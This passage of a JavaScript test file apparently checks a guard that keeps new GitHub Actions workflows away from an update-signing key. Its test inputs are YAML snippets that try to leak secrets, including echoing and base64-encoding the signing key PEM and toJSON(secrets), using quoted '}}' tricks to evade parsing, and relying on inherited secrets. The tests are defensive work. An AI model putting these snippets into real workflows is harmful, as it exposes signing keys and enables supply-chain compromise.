    assert.throws(() => guardUpdateSigningWorkflow(`jobs:\n  leak:\n    steps:\n      - run: echo \${{ ${expression} }}\n`, '.github/workflows/new.yml'));
  });
}
test('signing guard refuses the signing Environment in a new workflow', () => {
  assert.throws(() => guardUpdateSigningWorkflow('jobs:\n  leak:\n    runs-on: ubuntu-latest\n    environment: update-signing\n    steps:\n      - run: echo hi\n', '.github/workflows/new.yml'));
  assert.throws(() => guardUpdateSigningWorkflow("jobs:\n  leak:\n    runs-on: ubuntu-latest\n    environment:\n      name: ${{ inputs.environment }}\n    steps:\n      - run: echo hi\n", '.github/workflows/new.yml'));
});
// REVIEW5 R3-a in a new workflow: its third edit, and the toJSON form.
for (const expression of ["format('}}{0}', secrets.SDN_UPDATE_SIGNING_KEY_PEM)", "format('}}{0}', toJSON(secrets))"]) {
  test(`signing guard reads a quoted }} inside ${expression} in a new workflow`, () => {
    assert.throws(() => guardUpdateSigningWorkflow(`on: push\njobs:\n  leak:\n    runs-on: ubuntu-latest\n    steps:\n      - env:\n          K: \${{ ${expression} }}\n        run: echo "$K" | base64\n`, '.github/workflows/new.yml'));
  });
}
test('signing guard refuses an unterminated expression or string literal', () => {
  assert.throws(() => guardUpdateSigningWorkflow("jobs:\n  leak:\n    steps:\n      - run: echo ${{ format('}}', 1) \n", '.github/workflows/new.yml'));
  assert.throws(() => guardUpdateSigningWorkflow("jobs:\n  leak:\n    steps:\n      - run: echo ${{ format('a }} \n", '.github/workflows/new.yml'));
});
test('signing guard refuses a job in another workflow that calls a reusable workflow', () => {
  assert.throws(() => guardUpdateSigningWorkflow('on: push\njobs:\n  extra:\n    uses: someorg/somerepo/.github/workflows/x.yml@0123456789abcdef0123456789abcdef01234567\n', '.github/workflows/new.yml'));
});
test('signing guard accepts a named non-key secret and another literal environment', () => {
  guardUpdateSigningWorkflow("jobs:\n  deploy:\n    runs-on: ubuntu-latest\n    environment: production\n    if: github.ref == 'refs/heads/main'\n    steps:\n      - run: echo hi\n        env:\n          T: ${{ secrets.DOCKERHUB_TOKEN }}\n          S: ${{ secrets.MACOS_CSC_LINK != '' }}\n          F: ${{ format('}}{0}', secrets.DOCKERHUB_TOKEN) }}\n", '.github/workflows/new.yml');
});
test('signing guard refuses inherited secrets in other workflows', () => {
  assert.throws(() => guardUpdateSigningWorkflow('jobs:\n  leak:\n    uses: ./other.yml\n    secrets: inherit\n', '.github/workflows/ci.yml'));
});
